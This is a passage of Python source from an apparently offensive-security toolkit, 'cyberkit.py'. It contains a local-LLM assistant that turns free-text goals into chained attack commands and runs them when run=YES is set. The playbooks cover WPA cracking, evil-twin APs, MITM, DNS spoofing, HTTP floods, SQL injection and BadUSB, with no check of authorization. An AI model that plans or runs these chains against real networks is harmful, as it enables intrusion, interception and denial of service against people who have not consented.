    proc = _AI_STATE.get("server")
    if proc is not None and proc.poll() is None:
        try:
            proc.terminate()
        except Exception:
            pass


atexit.register(_ai_shutdown)


def _ai_http(url, messages, max_tokens, temp, timeout, on_token, state):
    payload = {"messages": messages, "max_tokens": int(max_tokens),
               "temperature": float(temp), "stream": bool(on_token)}
    req = urllib.request.Request(url + "/v1/chat/completions",
                                 data=json.dumps(payload).encode("utf-8"),
                                 headers={"Content-Type": "application/json"})
    t0 = time.time()
    if on_token:
        buf = []
        chunks = 0
        with urllib.request.urlopen(req, timeout=timeout) as r:
            for raw in r:
                line = raw.decode("utf-8", "replace").strip()
                if not line.startswith("data:"):
                    continue
                chunk = line[5:].strip()
                if chunk == "[DONE]":
                    break
                try:
                    obj = json.loads(chunk)
                except Exception:
                    continue
                delta = (obj.get("choices") or [{}])[0].get("delta", {}).get("content", "")
                if delta:
                    buf.append(delta)
                    chunks += 1
                    state["got"] = chunks
                    try:
                        on_token(delta)
                    except Exception:
                        pass
        elapsed = max(0.001, time.time() - t0)
        if chunks:
            _AI_STATE["tps"] = chunks / elapsed
        _AI_STATE["last_ms"] = int(elapsed * 1000)
        _AI_STATE["model"] = os.path.basename(_omni_model() or "")
        _AI_STATE["last_error"] = ""
        return "".join(buf).strip()
    with urllib.request.urlopen(req, timeout=timeout) as r:
        obj = json.loads(r.read().decode("utf-8", "replace"))
    text = (obj.get("choices") or [{}])[0].get("message", {}).get("content", "")
    tps = (obj.get("timings") or {}).get("predicted_per_second")
    if tps:
        _AI_STATE["tps"] = float(tps)
    _AI_STATE["last_ms"] = int((time.time() - t0) * 1000)
    _AI_STATE["model"] = os.path.basename(_omni_model() or "")
    _AI_STATE["last_error"] = ""
    return (text or "").strip()


def _ai_chat(messages, max_tokens=160, temp=0.3, timeout=180, on_token=None):
    url = _ai_ensure_server()
    if not url:
        system = next((m["content"] for m in messages if m["role"] == "system"), _AI_SYS)
        prompt = "\n".join("%s: %s" % (m["role"], m["content"])
                           for m in messages if m["role"] != "system")
        if on_token:
            return _ai_cli_stream(prompt, on_token, system=system,
                                  max_tokens=max_tokens, timeout=timeout, temp=temp)
        return _ai_cli_run(prompt, system=system, max_tokens=max_tokens,
                           timeout=timeout, temp=temp)
    state = {"got": 0}
    for attempt in (0, 1):
        try:
            return _ai_http(url, messages, max_tokens, temp, timeout, on_token, state)
        except Exception as e:
            _AI_STATE["last_error"] = repr(e)
            if attempt == 0 and not state["got"]:
                time.sleep(1.0)
                url = _ai_ensure_server(timeout=60, force=True)
                if not url:
                    break
            else:
                break
    return ""


def _ai_run(prompt, system=None, max_tokens=160, timeout=180, temp=0.3):
    messages = [{"role": "system", "content": system or _AI_SYS},
                {"role": "user", "content": prompt}]
    return _ai_chat(messages, max_tokens=max_tokens, temp=temp, timeout=timeout)


def _ai_stream(prompt, on_token, system=None, max_tokens=160, timeout=240, temp=0.3):
    messages = [{"role": "system", "content": system or _AI_SYS},
                {"role": "user", "content": prompt}]
    return _ai_chat(messages, max_tokens=max_tokens, temp=temp,
                    timeout=timeout, on_token=on_token)


def _ai_cli_run(prompt, system=None, max_tokens=160, timeout=180, temp=0.3):
    argv = _ai_cmd(max_tokens=max_tokens, system=system, temp=temp)
    if not argv:
        return ""
    argv += ["-p", prompt]
    t0 = time.time()
    try:
        r = subprocess.run(argv, stdin=subprocess.DEVNULL, capture_output=True,
                           text=True, timeout=timeout)
    except Exception:
        return ""
    blob = (r.stdout or "") + "\n" + (r.stderr or "")
    mm = re.search(r"Generation:\s*([\d.]+)\s*t/s", blob)
    if mm:
        _AI_STATE["tps"] = float(mm.group(1))
    _AI_STATE["last_ms"] = int((time.time() - t0) * 1000)
    return _ai_clean(r.stdout)


def _ai_cli_stream(prompt, on_token, system=None, max_tokens=160, timeout=240, temp=0.3):
    argv = _ai_cmd(max_tokens=max_tokens, system=system, temp=temp)
    if not argv:
        return ""
    argv += ["-p", prompt]
    try:
        proc = subprocess.Popen(argv, stdin=subprocess.DEVNULL,
                                stdout=subprocess.PIPE, stderr=subprocess.DEVNULL)
    except Exception:
        return ""
    got, pending, t0 = [], "", time.time()
    try:
        while True:
            chunk = proc.stdout.read(1)
            if not chunk:
                break
            if time.time() - t0 > timeout:
                break
            pending += chunk.decode("utf-8", "replace")
            if "[ Prompt:" in pending or "Exiting" in pending:
                break
            if len(pending) > 14:
                out, pending = pending[:-14], pending[-14:]
                got.append(out)
                try:
                    on_token(out)
                except Exception:
                    pass
        flush = pending.split("[ Prompt:")[0].split("Exiting")[0]
        if flush:
            got.append(flush)
            try:
                on_token(flush)
            except Exception:
                pass
    finally:
        try:
            proc.kill()
        except Exception:
            pass
    _AI_STATE["last_ms"] = int((time.time() - t0) * 1000)
    return _ai_clean("".join(got))


def _ai_words(text):
    return [w for w in re.findall(r"[a-z0-9_.\-]+", (text or "").lower())
            if len(w) > 2 and w not in _AI_STOP]


_AI_TOP_PORTS = ["21", "22", "23", "25", "53", "80", "110", "143", "443", "445",
                  "587", "993", "995", "1433", "3306", "3389", "5432", "5900",
                  "8080", "8443", "9200", "27017", "6379"]

# goal -> ordered stages. The planner never lets the model invent a stage.
_AI_PLAYBOOKS = [
    (("crack wifi", "wifi password", "break the wifi", "pmkid", "wpa handshake",
      "crack the handshake"), ["wifi", "handshake", "wpacrack"]),
    (("evil twin", "fake wifi", "fake ap", "rogue ap", "fake hotspot"),
     ["wifi", "softap", "eviltwin"]),
    (("subdomain", "subdomains", "sub enumeration"), ["subenum", "dnsxfr", "takeover"]),
    (("sqli", "sql injection", "sql inject"), ["sqli", "sqlixt"]),
    (("mitm", "man in the middle", "intercept", "sniff traffic", "poison"),
     ["arpmitm", "dnsspoof"]),
    (("flood", "dos", "ddos", "stress the site", "hammer"), ["httpflood", "slowloris"]),
    (("bluetooth", "ble spam", "pair bluetooth", "bt devices"), ["btrecon", "btconnect"]),
    (("tv", "roku", "chromecast", "smart tv"), ["tvscan", "tvctl"]),
    (("flipper", "infrared", "ir code", "ir blast", "remote control"),
     ["flipper", "ir"]),
    (("website", "web target", "the site", "web app", "http headers"),
     ["http", "secheaders", "techfp"]),
    (("subnet", "lan scan", "local network", "internal network"),
     ["portscan", "banner"]),
    (("open ports", "port scan", "service scan", "find open ports"),
     ["portscan", "banner", "tls"]),
    (("who is on my network", "see connected devices", "list my clients",
      "block a device", "kick a device", "control the devices on my wifi"),
     ["ctrl", "captive"]),
]


def _ai_op(text):
    """Full operator loop: goal -> ordered chain of exact module calls."""
    low = (text or "").lower()
    steps = []
    parts = re.split(r"\b(?:and then|then|after that|afterwards|followed by|"
                     r"and finally|finally|then also|->|;)\b", low)
    for part in parts:
        part = part.strip()
        if not part:
            continue
        plan = _ai_plan(part)
        if plan and not any(s["key"] == plan["key"] for s in steps):
            steps.append({"key": plan["key"], "cfg": plan["cfg"],
                          "touched": plan["touched"], "why": "matched the goal text"})
    if len(steps) < 2:
        for needles, keys in _AI_PLAYBOOKS:
            if any(n in low for n in needles):
                chain = []
                for k in keys:
                    if k not in TOOL_BY_KEY:
                        continue
                    hit = next((s for s in steps if s["key"] == k), None)
                    if hit is None:
                        tool = TOOL_BY_KEY[k]
                        hit = {"key": k,
                               "cfg": {f[0]: f[2] for f in tool["fields"]},
                               "touched": [],
                               "why": "playbook stage for this goal"}
                    chain.append(hit)
                for s in steps:
                    if not any(c["key"] == s["key"] for c in chain):
                        chain.append(s)
                steps = chain
                break
    if not steps:
        return []
    host = url = ""
    for s in steps:
        cfg = s["cfg"]
        host = host or cfg.get("host") or cfg.get("target") or ""
        url = url or cfg.get("url") or ""
    for s in steps:
        for f in TOOL_BY_KEY[s["key"]]["fields"]:
            name, _label, default = f[0], f[1], f[2]
            if s["cfg"].get(name) and s["cfg"].get(name) != default:
                continue
            if name in ("host", "target") and host:
                s["cfg"][name] = host
            elif name == "url" and url:
                s["cfg"][name] = url
    for s in steps:
        s["cmd"] = _ai_cmd_text({"key": s["key"], "cfg": s["cfg"],
                                  "touched": s["touched"]})
    return steps


_AI_ALIASES = [
    (("ir code", "infrared", "ir blaster", "nec", "sirc", "samsung32", "rc5", "remote control"), "ir", 16),
    (("fake wifi", "captive portal", "softap", "access point", "evil twin"), "softap", 16),
    (("handshake", "eapol", "pmkid"), "handshake", 14),
    (("deauth", "deauthenticate"), "deauth", 14),
    (("bluetooth scan", "bluetooth device", "bluetooth devices", "ble scan",
      "nearby bluetooth", "bluetooth recon"), "btrecon", 14),
    (("bluetooth off", "bluetooth on", "disable bluetooth", "enable bluetooth",
      "bluetooth adapter"), "btpower", 14),
    (("sub-ghz", "subghz", "433 mhz", "315 mhz"), "subghz", 14),
    (("sql injection", "sqli"), "sqli", 12),
    (("duckyscript", "bad usb", "badusb", "rubber ducky"), "badusb", 14),
    (("token", "jwt"), "jwt", 8),
    (("check headers", "security header", "header audit", "audit headers",
      "security headers"), "secheaders", 14),
    (("http headers", "status code", "response header", "site headers"), "http", 12),
    (("full scan", "fullscan", "everything at once", "deep scan"), "fullscan", 12),
    (("block device", "block a device", "block client", "block the phone",
      "kick device", "kick the client", "evict device", "device roster",
      "who is connected", "list clients", "throttle device", "limit bandwidth",
      "isolate device", "quota"), "ctrl", 18),
    (("enrolled devices", "portal devices", "who joined the portal"), "captive", 16),
    (("port scan", "portscan", "open port", "open ports", "tcp scan", "scan ports",
      "top ports", "scan tcp"), "portscan", 18),
    (("subnet sweep", "cidr sweep", "sweep subnet", "host discovery"), "cidr", 14),
]


def _ai_rank(text, n=3, min_score=0):
    low = (text or "").lower()
    qw = _ai_words(low)
    scored = []
    for t in TOOLS:
        hay = ("%s %s %s %s" % (t["key"], t["name"], t["desc"], t["cat"])).lower()
        body = HELP.get(t["key"], "").lower()
        score = 0
        if re.search(r"\b%s\b" % re.escape(t["key"]), low):
            score += 12
        if t["name"].lower() in low:
            score += 12
        for w in qw:
            if w == t["key"]:
                continue
            if w in hay:
                score += 4
            elif w in body:
                score += 1
        cat = t["cat"].lower()
        if cat in qw:
            score += 2
        if (t["key"] == "portscan"
                and re.search(r"\b(?:\d{1,3}\.){3}\d{1,3}(?:/\d{1,2})?\b", low)
                and re.search(r"\b(scan|sweep|open|ports?|tcp)\b", low)):
            score += 10
        for phrases, alias_key, bonus in _AI_ALIASES:
            if t["key"] == alias_key and any(p in low for p in phrases):
                score += bonus
                break
        if score >= max(1, min_score):
            scored.append((score, t["key"]))
    scored.sort(key=lambda x: (-x[0], x[1]))
    return [k for _, k in scored[:n]]


def _ai_ctx(key):
    t = TOOL_BY_KEY.get(key)
    if not t:
        return ""
    ins = ", ".join("%s=%s" % (f[0], f[2]) for f in t["fields"][:7]) or "none"
    return ("%s [%s] %s -- %s\ninputs: %s\n%s" %
            (t["key"], t["cat"], t["name"], t["desc"], ins,
             HELP.get(key, "")[:280]))


def _split_opts(label):
    if "/" not in label:
        return []
    return [x.strip() for x in label.split("/") if x.strip() and " " not in x.strip()]


def _ai_plan(text):
    """turn free text into an exact module call, using the registry, not the model."""
    low = (text or "").lower()
    low = (low.replace("volume up", "volup").replace("volume down", "voldown")
              .replace("volume mute", "mute"))
    kv = {}
    for m in re.finditer(r"\b([a-z_]{2,20})=(\"[^\"]*\"|'[^']*'|[^\s]+)", text or ""):
        kv[m.group(1)] = m.group(2).strip("'\"")
    ranked = _ai_rank(text, 4)
    key = ranked[0] if ranked else None
    if not key:
        return None
    tool = TOOL_BY_KEY[key]
    cfg = {f[0]: f[2] for f in tool["fields"]}
    touched = set()
    for k, v in kv.items():
        if k in cfg:
            cfg[k] = v
            touched.add(k)
    urls = re.findall(r"https?://[^\s'\"]+", text or "")
    ips = re.findall(r"\b(?:\d{1,3}\.){3}\d{1,3}(?:/\d{1,2})?\b", text or "")
    macs = re.findall(r"\b(?:[0-9a-fA-F]{2}:){5}[0-9a-fA-F]{2}\b", text or "")
    hosts = re.findall(r"\b(?:[a-z0-9-]+\.)+[a-z]{2,24}\b", low)
    files = re.findall(r"(?:~|\.{0,2}/)?[\w./-]+\.(?:ir|sub|rfid|nfc|ibtn|hid|txt|json|pcap)\b",
                       text or "")
    for f in tool["fields"]:
        k, label, _ = f
        if k in kv:
            continue
        lk = k.lower()
        before = cfg.get(k)
        if lk in ("url", "target", "endpoint") and urls:
            cfg[k] = urls[0]
        elif lk in ("host", "ip") and ips:
            cfg[k] = ips[0]
        elif lk == "subnet" and ips:
            cfg[k] = ips[0] if "/" in ips[0] else ips[0].rsplit(".", 1)[0] + ".0/24"
        elif lk == "domain" and (hosts or ips):
            cfg[k] = (hosts or ips)[0]
        elif lk == "mac" and macs:
            cfg[k] = macs[0]
        elif lk == "mac":
            cfg[k] = ""
        elif lk in ("file", "wordlist") and files:
            cfg[k] = files[0]
        elif lk == "port":
            masked = re.sub(r"\b(?:\d{1,3}\.){3}\d{1,3}(?:/\d{1,2})?\b", " ", low)
            m = (re.search(r"\bport\s*[:=]?\s*(\d{1,5})\b", low)
                 or re.search(r"\b(\d{1,5})\b", masked))
            if m:
                cfg[k] = m.group(1)
        elif lk == "ports":
            m = re.search(r"\bports?\s*[:=]?\s*([\d,\-\s]{1,40})", low)
            tm = re.search(r"\btop\s+(\d{1,3})\s*ports?\b", low)
            if m:
                cfg[k] = re.sub(r"\s+", ",", m.group(1).strip(" ,")) or cfg[k]
            elif tm:
                n = max(1, min(len(_AI_TOP_PORTS), int(tm.group(1))))
                cfg[k] = ",".join(_AI_TOP_PORTS[:n])
            elif len(ips) > 1:
                cfg[k] = ",".join(x.split("/")[0] for x in ips[1:4])
        elif lk == "bssid" and macs:
            cfg[k] = macs[0]
        elif lk == "pcap" and files:
            cfg[k] = files[0]
        elif lk == "band":
            m = re.search(r"\b(2\.4|2,4|5|6)\s*ghz", low)
            if m:
                v = m.group(1).replace(",", ".")
                cfg[k] = "6" if v == "6" else ("5" if v == "5" else "2.4")
        elif lk == "target" and ips:
            cfg[k] = ips[0]
        elif lk == "gateway" and len(ips) > 1:
            cfg[k] = ips[1]
        elif lk == "method":
            m = re.search(r"\b(get|post|put|delete|head|patch|options)\b", low)
            if m:
                cfg[k] = m.group(1).upper()
        elif lk == "brand":
            for opt in ("samsung", "lg", "sony"):
                if re.search(r"\b%s\b" % opt, low):
                    cfg[k] = opt
                    break
        elif lk == "button":
            for opt in ("power", "volup", "voldown", "mute", "home", "back", "up",
                        "down", "left", "right", "ok", "netflix", "youtube", "input",
                        "info", "ch_next", "ch_prev"):
                if re.search(r"\b%s\b" % re.escape(opt), low):
                    cfg[k] = opt
                    break
        elif lk == "protocol":
            for opt in ("NECext", "Samsung32", "SIRC20", "SIRC15", "SIRC", "JVC",
                        "RC5", "NEC"):
                if re.search(r"\b%s\b" % re.escape(opt.lower()), low):
                    cfg[k] = opt
                    break
        elif lk in ("iface", "interface", "device"):
            m = re.search(r"\b(wlan\d+|ap0|hci\d+|rmnet\w*|eth\d+)\b", low)
            if m:
                cfg[k] = m.group(1)
        elif lk in ("hash", "digest"):
            m = re.search(r"\b([a-f0-9]{16,128})\b", low)
            if m:
                cfg[k] = m.group(1)
        elif lk == "token":
            m = re.search(r"eyJ[\w-]+\.[\w-]+\.[\w-]+", text or "")
            if m:
                cfg[k] = m.group(0)
        elif lk == "ssid":
            m = (re.search(r"ssid\s*[:=]?\s*[\"']([^\"']{2,32})[\"']", text or "", re.I) or
                 re.search(r"ssid\s*[:=]?\s*([\w.-]{2,32})", text or "", re.I))
            if m:
                cfg[k] = m.group(1).strip()
        elif lk == "pass":
            m = (re.search(r"(?:pass|password|wpa)\s*[:=]?\s*[\"']([^\"']{4,63})[\"']",
                           text or "", re.I) or
                 re.search(r"(?:pass|password|wpa)\s*[:=]?\s*([\w!@#$%^&*.-]{4,63})",
                           text or "", re.I))
            if m:
                cfg[k] = m.group(1)
        elif lk in ("seconds", "threads", "delay", "timeout", "repeats"):
            pats = {"seconds": r"(\d+)\s*(?:s\b|sec|seconds?)",
                    "threads": r"(\d+)\s*threads?",
                    "delay": r"(\d+(?:\.\d+)?)\s*(?:s\b|sec|seconds?|delay)",
                    "timeout": r"(\d+)\s*(?:s\b|sec|timeout)",
                    "repeats": r"(\d+)\s*(?:x\b|repeats?)"}
            m = re.search(pats[lk], low)
            if m:
                cfg[k] = m.group(1)
        if lk == "action":
            opts = _split_opts(label)
            if opts:
                for opt in opts:
                    if re.search(r"\b%s\b" % re.escape(opt.lower()), low):
                        cfg[k] = opt
                        break
            else:
                m = re.search(r"\baction\s*[:=]?\s*([a-z0-9_]+)", low)
                if m and m.group(1) in (label or "").lower():
                    cfg[k] = m.group(1)
        val = str(cfg.get(k, ""))
        appears = (len(val) >= 3 and
                   re.search(r"(?<![\w])%s(?![\w])" % re.escape(val.lower()), low) is not None)
        if val != str(before) or appears:
            touched.add(k)
    if key == "ir":
        if "file" in touched:
            cfg["action"] = "file"
        elif "universal" in low:
            cfg["action"] = "universal"
        elif "address" in touched or "command" in touched:
            cfg["action"] = "send"
        elif "brand" in touched or "button" in touched:
            cfg["action"] = "button"
    return {"key": key, "cfg": cfg, "touched": sorted(touched), "query": text or ""}


def _ai_imperative(text):
    low = (text or "").strip().lower()
    question = re.match(r"^(what|how|why|which|who|when|where|explain|describe|"
                        r"tell me|show me how|is |are |can |could |does |do )\b", low)
    if not question:
        return True
    return bool(re.search(r"\b(start|stop|run|scan|send|crack|capture|probe|play|"
                          r"decode|encode|generate|compile|connect|pair|dump|brute|"
                          r"spoof|sniff|install|launch)\b", low))


def _ai_cmd_text(plan):
    if not plan:
        return ""
    tool = TOOL_BY_KEY[plan["key"]]
    parts = ["python3", "cyberkit.py", tool["key"]]
    touched = set(plan.get("touched", []))
    for k, _, default in tool["fields"]:
        v = plan["cfg"].get(k, "")
        if v == "":
            continue
        if k == "action" or k in touched or v != default:
            parts.append("%s=%s" % (k, v))
    return " ".join(shlex.quote(p) if (" " in p or "&" in p) else p for p in parts)


def _ai_answer(text, max_tokens=110):
    keys = _ai_rank(text, 1, 4)
    if not keys:
        if _omni_has_context():
            ans = _omni_answer(text, max_tokens=max_tokens)
            if ans:
                return ans
        return _ai_run(
            "Answer this as coder135, the cyberkit operator assistant, in at most two "
            "sentences. You know every cyberkit module by name. If you do not know, "
            "say so in one line. Question: %s" % text,
            system=_AI_SYS_CHAT, max_tokens=max_tokens, temp=0.2)
    ctx = _ai_ctx(keys[0])
    prompt = ("NOTE: %s\n\nQuestion: %s\n\nRewrite the note in one sentence. "
              "No new facts." % (ctx, text))
    return _ai_run(prompt, system=_AI_SYS_CHAT, max_tokens=max_tokens, temp=0.1)


def _ai_brief(key):
    """instant, deterministic briefing used by the UI on every selection."""
    t = TOOL_BY_KEY.get(key)
    if not t:
        return ""
    body = HELP.get(key, "")
    body = re.split(r"(?<=[.!?])\s+", body.strip())
    lead = " ".join(body[:2])
    ins = ", ".join(f[0] for f in t["fields"][:4]) or "no inputs"
    return "%s // %s -- %s [%s]" % (t["name"], t["cat"], lead[:210], ins)


def _ai_status_lines():
    y = []
    b, m = _ai_bin(), _omni_model()
    y.append(("engine   llama.cpp server + one-shot fallback, %s threads" % _ai_threads(),
              "info"))
    if not b:
        y.append(("binary   llama-cli not found in PATH", "err"))
    else:
        y.append(("binary   %s" % b, "ok"))
    if not m:
        y.append(("model    no .gguf under ~/models or ~/models/gguf", "err"))
    else:
        size = os.path.getsize(m) / 1048576.0
        y.append(("model    %s  %.0f MB" % (m, size), "ok"))
    if _AI_STATE["tps"]:
        y.append(("speed    %.1f tok/s generation, last call %d ms" %
                  (_AI_STATE["tps"], _AI_STATE["last_ms"]), "ok"))
    if _AI_STATE.get("last_error"):
        y.append(("error    " + str(_AI_STATE["last_error"])[:64], "err"))
    up = _ai_health(timeout=0.4)
    y.append(("endpoint %s  %s" % (_ai_server_url(),
                                    "up" if up else "cold (starts on first ask)"),
               "ok" if up else "info"))
    try:
        st = _omni_stats()
        y.append(("memory   %d facts, %d knowledge docs, %d turns in ~/.omni_core"
                  % (st["memories"], st["knowledge"], st["conversations"]),
                  "ok" if st["memories"] or st["knowledge"] else "info"))
    except Exception:
        y.append(("memory   ~/.omni_core unavailable", "err"))
    proj = _omni_mmproj()
    if proj:
        ok, why = _omni_vision_check()
        y.append(("vision   %s  (%s)" % ("ready" if ok else "projector only", why),
                  "ok" if ok else "info"))
    y.append(("catalog  %d modules indexed for retrieval" % len(TOOLS), "info"))
    y.append(("policy   local model, local files, no external API", "info"))
    return y


def t_ai(cfg, emit):
    action = (cfg.get("action", "status") or "status").strip().lower()
    q = (cfg.get("q") or "").strip()
    module = (cfg.get("module") or "").strip().lower()
    if action == "status":
        for line, tag in _ai_status_lines():
            emit(line, tag)
        emit("actions: ask / explain / suggest / chat / models", "info")
        return
    if action == "models":
        models = _ai_models()
        if not models:
            emit("no gguf models found under ~/models", "err")
            return
        for path, size in models:
            emit("%8.0f MB  %s" % (size / 1048576.0, path), "out")
        emit("set CYBERKIT_AI_MODEL=/path/to.gguf to pin one", "info")
        return
    if action in ("ask", "chat"):
        if not q:
            if not sys.stdin.isatty() or threading.current_thread() is not threading.main_thread():
                emit("chat needs a terminal. in the UI press ^A.", "info")
                return
            emit("coder135 chat - blank line or Ctrl-D exits", "info")
            while True:
                try:
                    q = input("you> ").strip()
                except (EOFError, KeyboardInterrupt):
                    break
                if not q:
                    break
                if q.lower() in ("exit", "quit"):
                    break
                ans = _ai_answer(q)
                emit("coder135> " + (ans or "[no model output]"), "ok" if ans else "err")
            return
        if not _ai_ready():
            emit("local model unavailable - run: python3 cyberkit.py ai action=status", "err")
            return
        emit("you> " + q, "info")
        keys = _ai_rank(q, 1)
        if keys:
            emit("ref      " + _ai_ctx(keys[0]).splitlines()[0], "info")
            emit("inputs   " + (" ".join(f[0] for f in TOOL_BY_KEY[keys[0]]["fields"]) or "none"),
                 "info")
        plan = _ai_plan(q) if _ai_imperative(q) else None
        if plan:
            emit("command  " + _ai_cmd_text(plan), "ok")
        ans = _ai_answer(q)
        for line in textwrap.wrap(ans or "[no model output]", 84):
            emit("coder135> " + line, "ok" if ans else "err")
        return
    if action == "explain":
        key = module or (cfg.get("key") or "").strip().lower()
        if not key:
            ranked = _ai_rank(q, 1) if q else []
            key = ranked[0] if ranked else ""
        tool = TOOL_BY_KEY.get(key)
        if not tool:
            emit("which module? set module=<key>  (python3 cyberkit.py --list)", "err")
            return
        emit("%s [%s] -- %s" % (tool["name"], tool["cat"], key), "info")
        for line in textwrap.wrap(HELP.get(key, ""), 84):
            emit(line, "out")
        if _ai_ready():
            prompt = ("Explain this cyberkit module to an operator in two sentences. "
                      "Module: %s\n%s" % (key, HELP.get(key, "")))
            ans = _ai_run(prompt, max_tokens=90)
            if ans:
                emit("coder135> " + ans, "ok")
        return
    if action == "suggest":
        if not q:
            emit("say what you want: ai action=suggest q=\"scan 10.0.0.1 top ports\"", "err")
            return
        plan = _ai_plan(q)
        if not plan:
            emit("no module matched. try --list or name a module key.", "err")
            return
        emit("intent   %s" % plan["key"], "info")
        emit("command  %s" % _ai_cmd_text(plan), "ok")
        tool = TOOL_BY_KEY[plan["key"]]
        emit("about    %s" % HELP.get(plan["key"], "")[:240], "info")
        if _ai_ready():
            ans = _ai_run("Operator request: %s\nChosen module: %s\nWhy this is the right "
                          "tool, in two sentences." % (q, plan["key"]), max_tokens=80)
            if ans:
                emit("coder135> " + ans, "ok")
        if (cfg.get("run") or "").strip().upper() == "YES":
            emit("executing through %s" % plan["key"], "info")
            tool["func"](plan["cfg"], emit)
        else:
            emit("add run=YES to execute it here, or copy the command", "info")
        return
    if action in ("op", "chain"):
        if not q:
            emit('usage: ai action=op q="scan 10.0.0.0/24 then grab banners"', "err")
            return
        steps = _ai_op(q)
        if not steps:
            emit("no chain matched. name a goal: wifi, evil twin, site, sqli, tv, flood, mitm",
                 "err")
            return
        emit("goal     " + q, "info")
        for i, s in enumerate(steps, 1):
            emit("step %-2d  %-12s %s" % (i, s["key"], s["cmd"]), "ok")
            emit("          %s" % s["why"], "info")
        if (cfg.get("run") or "").strip().upper() == "YES":
            for i, s in enumerate(steps, 1):
                emit("=== executing %d/%d: %s ===" % (i, len(steps), s["key"]), "info")
                tool = TOOL_BY_KEY.get(s["key"])
                if tool:
                    tool["func"](s["cfg"], emit)
        else:
            emit("add run=YES to execute the whole chain in order", "info")
        return
    if action == "model":
        m = (cfg.get("model") or "").strip()
        if m and m.lower() != "auto":
            p = os.path.abspath(os.path.expanduser(m))
            if not os.path.isfile(p):
                emit("no such file: %s" % p, "err")
                return
            conf = _omni_cfg()
            conf["model_path"] = p
            _omni_save(_OMNI_CFG, conf)
            emit("model pinned: %s" % p, "ok")
            emit("every ai/omni call now uses it", "info")
            return
        if m.lower() == "auto":
            conf = _omni_cfg()
            conf["model_path"] = ""
            _omni_save(_OMNI_CFG, conf)
            emit("model pin cleared, auto ranking back on", "ok")
            return
        state = _bundle_state()
        if state.get("bundled"):
            emit("bundle     %s" % state.get("dir", _BUNDLE_CACHE), "info")
            man = state.get("manifest") or {}
            for mm in man.get("models", []):
                emit("  %-38s %8.1f MB  sha %s" %
                     (mm["name"], mm.get("size", 0) / 1048576.0,
                      str(mm.get("sha256"))[:12]), "out")
        active = _ai_model()
        bdir = (state.get("dir") or "") if state.get("bundled") else ""
        for path, size in _ai_models():
            tag = " <- active" if path == active else ""
            if bdir and path.startswith(bdir):
                tag += " [bundled]"
            emit("%8.1f MB  %s%s" % (size / 1048576.0, path, tag), "out")
        emit("pin with: ai action=model model=/path/to.gguf   (auto to unpin)", "info")
        return
    if action == "offline":
        state = _bundle_state()
        emit("ai runtime   local llama.cpp, no api, no telemetry", "ok")
        emit("model       %s" % (_ai_model() or "none"), "info")
        emit("binary      %s" % (_ai_bin() or "llama-cli missing"), "info")
        emit("endpoint    %s (loopback only)" % _ai_server_url(), "info")
        man = (state.get("manifest") or {}).get("models", []) if state.get("bundled") else []
        emit("bundle      %s" % ("%d model(s) embedded in this file" % len(man)
                                 if man else "none embedded here (run: bundle)"), "info")
        emit("memory db   %s" % _OMNI_DB, "info")
        emit("network     the assistant never opens a socket off this device", "ok")
        for v in ("http_proxy", "https_proxy", "HTTP_PROXY", "HTTPS_PROXY",
                  "OPENAI_API_KEY", "ANTHROPIC_API_KEY", "GEMINI_API_KEY"):
            if os.environ.get(v):
                emit("note        %s is set in the env but the assistant ignores it" % v,
                     "info")
        net = [t["key"] for t in TOOLS if t["cat"] in ("WEB", "ATK", "MITM", "NET", "RECN")]
        emit("note        %d offensive modules do use the network - the assistant does not"
             % len(net), "info")
        return
    if action == "bundle":
        picks = _bundle_targets((cfg.get("model") or "").strip())
        if not picks:
            emit("no gguf models found under ~/models/gguf", "err")
            return
        out = (cfg.get("out") or "").strip() or os.path.join(
            os.path.dirname(os.path.abspath(__file__)), "cyberkit-standalone.pyz")
        total = sum(os.path.getsize(p) for p in picks)
        emit("models", "info")
        for p in picks:
            emit("  %-46s %8.1f MB" % (p, os.path.getsize(p) / 1048576.0), "out")
        emit("output     %s" % out, "info")
        emit("bundle     %.1f MB" % (total / 1048576.0), "info")
        if (cfg.get("run") or "").strip().upper() != "YES":
            emit("add run=YES to write the standalone build", "info")
            return
        path, embedded = _bundle_build(picks, out)
        emit("wrote %s with %d model(s) inside (%.1f MB)" %
             (path, len(embedded), os.path.getsize(path) / 1048576.0), "ok")
        emit("run it anywhere: python3 %s" % path, "info")
        return
    emit("action must be status/models/ask/explain/suggest/op/chat/model/offline/bundle",
         "err")


def t_omni(cfg, emit):
    action = (cfg.get("action") or "status").strip().lower()
    q = (cfg.get("q") or "").strip()
    content = (cfg.get("content") or "").strip() or q
    title = (cfg.get("title") or "").strip()
    category = (cfg.get("category") or "general").strip() or "general"
    tags = (cfg.get("tags") or "").strip()
    mkey = (cfg.get("key") or "").strip()
    file = (cfg.get("file") or "").strip()
    image = (cfg.get("image") or "").strip()
    mid = (cfg.get("id") or "").strip()
    field = (cfg.get("field") or "").strip().lower()
    value = (cfg.get("value") or "").strip()

    if action == "status":
        b, m = _ai_bin(), _omni_model()
        emit("binary   %s" % (b or "llama-cli missing"), "ok" if b else "err")
        if m:
            emit("model    %s  %.0f MB" % (m, os.path.getsize(m) / 1048576.0), "ok")
        else:
            emit("model    no gguf weights - set CYBERKIT_OMNI_MODEL or ~/.omni_core/config.json",
                 "err")
        main9, size9 = _omni_main9b()
        if main9:
            emit("9b       %s  %.1f GB" % (main9, size9 / 1073741824.0), "ok")
        else:
            emit("9b       main 9B weights missing - only the mmproj projector is present; "
                 "a projector cannot load without the main gguf", "err")
        proj = _omni_mmproj()
        if proj:
            emit("mmproj   %s  %.0f MB" % (proj, os.path.getsize(proj) / 1048576.0), "info")
            ok, why = _omni_vision_check()
            emit("vision   %s (%s)" % ("ready" if ok else "off", why), "ok" if ok else "info")
        else:
            emit("mmproj   none found", "info")
        try:
            st = _omni_stats()
            emit("memory   %d facts / %d knowledge / %d turns  (%s)" %
                 (st["memories"], st["knowledge"], st["conversations"], _OMNI_DB), "ok")
            if st["categories"]:
                emit("         categories: " + ", ".join(
                    "%s=%d" % (k, v) for k, v in sorted(st["categories"].items())), "info")
        except Exception as e:
            emit("memory   db error: %r" % e, "err")
        p = _omni_persona()
        emit("persona  %s  owner=%s  voice=%s" %
             (p.get("name"), p.get("owner"), str(p.get("voice", ""))[:60]), "info")
        train = os.path.join(_OMNI_TRAIN_DIR, "omni_dataset.jsonl")
        if os.path.isfile(train):
            n = sum(1 for _ in open(train, "r", encoding="utf-8", errors="ignore"))
            emit("dataset  %d training samples  %s" % (n, train), "ok")
        else:
            emit("dataset  none - run omni action=train after adding memory", "info")
        mi = _omni_meminfo()
        if mi:
            avail = mi.get("MemAvailable", 0) / 1024.0
            total = mi.get("MemTotal", 0) / 1048576.0
